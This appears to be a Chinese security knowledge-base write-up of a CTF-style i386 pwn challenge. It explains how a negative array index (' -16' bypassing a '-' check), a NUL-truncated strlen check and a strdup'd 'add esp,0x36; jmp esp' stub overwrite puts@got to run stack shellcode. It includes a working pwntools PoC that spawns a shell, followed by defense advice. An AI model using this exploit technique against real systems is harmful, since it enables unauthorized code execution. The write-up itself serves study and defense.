---
id: binary-pwn-stack-negative-index-strdup-got-stub-jmp-esp-shellcode
title: 数组负下标把 strdup 出来的跳板指针写进 puts@got：NUL 截断绕过 strlen 的 8 字节检查，call puts 时执行 `add esp,0x36; jmp esp` 落到栈上 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: negative-index-strdup-got-jmp-esp-stub-shellcode
tags:
- pwn
- stack
- i386
- negative-index
- oob-write
- got-overwrite
- shellcode
- jmp-esp
- strlen-bypass
- strdup
- nx-disabled
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:01+08:00'
  notes: 已对照原文与截图核对：list[index]=strdup(buf) 负下标(输入" -16"绕过 nptr != "-")、strlen NUL 截断绕过8字节检查、add esp,0x36;jmp esp 跳板(0x30+5+1)、puts@got 位于 list[-16]、vmmap 中 0x804a000 与 heap 为 rwxp；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-negative-index-strdup-got-stub-jmp-esp-shellcode/
draft: false
kb_aliases:
- 数组负下标 GOT 写跳板
- strdup 指针覆盖 GOT
- strlen NUL 截断绕过 8 字节长度检查
- add esp jmp esp GOT 跳板
- list[index] 负下标覆写 puts@got
- strdup to GOT jmp esp shellcode
---

## 一句话结论

32 位菜单程序把留言存进 `list[index] = strdup(buf)`，`index` 来自 `atoi(nptr)` 却只做 `index <= 64 && nptr != '-'` 检查：在 slot 输入前导空格加负数（如 `" -16"`），`atoi` 跳空格读出 `-16`、`nptr` 首字符不是 `'-'`，于是把 `strdup(buf)` 返回的指针写到 `list[-16]`（本二进制里正好是 `puts@got`）。同一段 `buf` 的前 8 字节受 `strlen(buf) > 8` 检查——把 `buf` 构造为 `跳板 + "\x00" + shellcode`，`strlen` 只看跳板 5 字节直接放行；`strdup` 只复制到 `\x00`，堆上那块可执行的 5 字节就是 `add esp,0x36; jmp esp`。下一次循环 `call _puts` 经被改的 GOT 跳到跳板，`esp += 0x36` 后 `jmp esp` 落在栈上 `buf` 里的 shellcode 起始处——NX 关闭时直接 getshell。

## 原理

- **负下标 OOB 写**：源码逻辑（反编译）近似为：
  `index = atoi(&nptr); if (index <= 64 && nptr != '-') list[index] = strdup(&buf);`
  `atoi` 会跳过前导空白再解析：向「Which message slot?」发 `" -16"`（空格开头），`nptr` 第一个字符是空格、不等于 `'-'`，而 `index` 是负数天然满足 `index <= 64`。于是 `list[-16] = strdup(&buf)` 越界写到 `list` 之前的某个 dword。
- **写到 GOT**：`list` 是 `char *list[]` 指针数组，`list[-16]` 落到的内存位置在本二进制（Partial RELRO、No PIE）里就是 `puts@got`。写入的值是 `strdup(&buf)` 的堆指针——GOT 槽从「puts 的地址」变成「指向一块堆内存的指针」。
- **堆可执行**：保护是 `NX disabled`（`vmmp` 里 0x804a000 起的 GOT 页和 `[heap]` 都是 `rwxp`），因此 GOT 指向的堆块可以直接当代码执行。写进 GOT 的代码来自 `strdup` 复制的那段字符串（`strdup` 会在堆上分配并复制到 `\x00`）。
- **绕过 8 字节长度检查**：`if (strlen(&buf) > 8) { puts("Message too long, truncated."); ... }`。`strlen` 遇到 `\x00` 截断，因此发 `jump + "\x00" + shellcode` 时 `strlen` 只算到 `jump`（5 字节）≤ 8——检查通过；`jump` 之后的 shellcode 仍在 `buf` 里（栈上），只是不被 `strlen`/`strdup` 看到。
- **`strdup` 的边界正好是跳板长度**：`strdup` 复制到 NUL，因此堆上那 5 字节正好是 `add esp,0x36; jmp esp`（`83 C4 36 FF E4`），后面没有多余 NUL 也无所谓（不会被执行到）。
- **跳板偏移 0x36 的来历**：在循环里 `call _puts`（"I'm busy…"提示）处下断、`si` 进 `call` 后看栈：此时 `buf` 在 `esp + 0x30`；`buf` 内容为 `jump(5) + NUL(1) + shellcode`，所以 `esp + 0x30 + 5 + 1 = esp + 0x36` 就是 shellcode 起点。跳板 `add esp,0x36; jmp esp` 执行后 `esp` 正指向 shellcode，`jmp esp` 跳进去。
- **触发时机**：GOT 被改后，循环下一轮开头（或任意后续 `puts` 调用点）执行 `call _puts` 就会跳进被写入的 GOT 值——注意这条路径是「call puts 前先把返回地址压栈」，所以 `esp` 与之前断点位置的关系要对齐（断的就是同一个 `call _puts` 位置）。

## 触发条件

- i386、No PIE（`list`/GOT 地址固定）、NX 关闭（堆或数据页可执行；若堆不可执行则需要把跳板直接写进可执行页的 GOT 页本身）。
- 程序有「指针数组 + 用户可控下标」的写入 `list[index] = strdup(buf)`，下标校验只挡住了 `'-'` 开头而没用 `atoi` 结果做下界判断（前导空白/`+`/`\t` 等都能绕过 `nptr != '-'`）。
- `list[-k]` 能刚好落到某个会被调用的 GOT 槽（本二进制里用 `list[-16]` 命中 `puts@got`，其他构建需 gdb 对偏移）。
- 存在以 `strlen(buf) > N` 为准的截断检查，而写入/复制都只到 `\x00`，栈上 `\x00` 之后还能留数据（buf 大小足够放 `jump + NUL + shellcode`）。
- 能通过 gdb 量出 `call` 时 `buf` 与 `esp` 的偏移，且 `jump` 长度 ≤ 长度检查上限。

## 利用步骤

1. gdb 在循环的 `call _puts` 处下断，`si` 进 `call`，算 `buf` 离 `esp` 的偏移（实例为 0x30）。
2. `jump = asm("add esp,0x36; jmp esp;")`：`0x30 + len(jump) + 1 = 0x36`；发 `jump + b"\x00" + asm(shellcraft.sh())` 作为 message（`strlen` 只看 5 字节，shellcode 藏在 NUL 后）。
3. 发 slot：`" -16"`（前导空格；`atoi(" -16") = -16`，首字符是空格不是 `'-'`）→ `list[-16] = strdup(buf)` 命中 `puts@got`→ 堆上 5 字节跳板。
4. 循环继续 → `call _puts` 经 GOT 跳到跳板：`add esp,0x36` → 指向 NUL 后的 shellcode → `jmp esp` 执行。
5. 拿到 shell。注意 `list[-16]`、0x30/0x36 等常量依二进制而变化，需按 gdb 重测。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')                      # 原题远程地址略

jump = asm("add esp,0x36; jmp esp;")        # 5 字节；0x30 + 5 + 1 = 0x36
p.sendafter(b"I'm busy. Please leave your message:\n", jump + b'\x00' + asm(shellcraft.sh()))
p.sendafter(b"Which message slot?", b" -16")   # atoi(" -16") = -16; 首字符 ' ' != '-'
p.interactive()
```

说明：`-16`（使 `list[-16]` 落到 `puts@got`）与跳板的 `0x36` 是原二进制实测值；换二进制需重新用 gdb 在 `call _puts`（如 0x0804861d）处看栈布局。原 exp 用 `sda/sl` 直接 sendline；`read(0, &nptr, 0x10)` 读到的 `" -16"` 需按实际收包调整换行。

## 变体与关联

- **同类「负下标」改写**：菜单下标负数导致 `fgets` 写到自身返回地址（[[binary-pwn-stack-negative-index-fgets-return-address-jmp-rax-shellcode]]）、数字输入写栈数组跳过返回地址（[[binary-pwn-stack-numeric-input-array-oob-loop-counter-stack-shellcode]]）、堆菜单负索引读（[[binary-pwn-heap-menu-negative-index-show-leak]]）。
- **GOT 写跳板 vs 直接写 GOT**：若可执行页包含 GOT 页（如本例 0x804a000 段 rwxp），也可以直接把若干字节指令写进 GOT 页；本例是经 `strdup` 把指令放到可执行堆上，GOT 只存指针。
- **同类短跳板**：栈溢出后返回地址填 `jmp esp` 并在返回槽后放 `sub esp,X; jmp esp`（[[binary-pwn-stack-short-overflow-injected-sub-esp-jmp-esp-stub-shellcode]]）；`fini_array` 劫持 bss shellcode（[[binary-pwn-fini-array-hijack-bss-shellcode]]）。
- **边界**：若 NX 开启且堆不可执行，需要把跳板写到可执行页（如 GOT 页本身若 rwx）或改用 ROP；若下标检查用 `atoi` 结果做 `(unsigned)index < n` 比较则负下标被挡。

## 检测与防御

- **代码**：数组下标必须先转 `unsigned`/用 `strtoul` 并做 `index < len` 边界检查，不能只查上界或拿字符串首字符猜正负；不要用 `atoi` 做边界输入。
- **构建**：开启 NX（堆/数据页不可执行）可让「GOT→堆跳板」失效；Full RELRO 把 GOT 置只读；PIE 增加地址未知度。
- **审计/检测**：定位 `list[index] = strdup(...)` 类指针数组写入，检查 `atoi`/`strtol` 负数与前导空白；运行期可用 seccomp/CFI 或看栈上 `add esp; jmp esp` 特征字节序列。
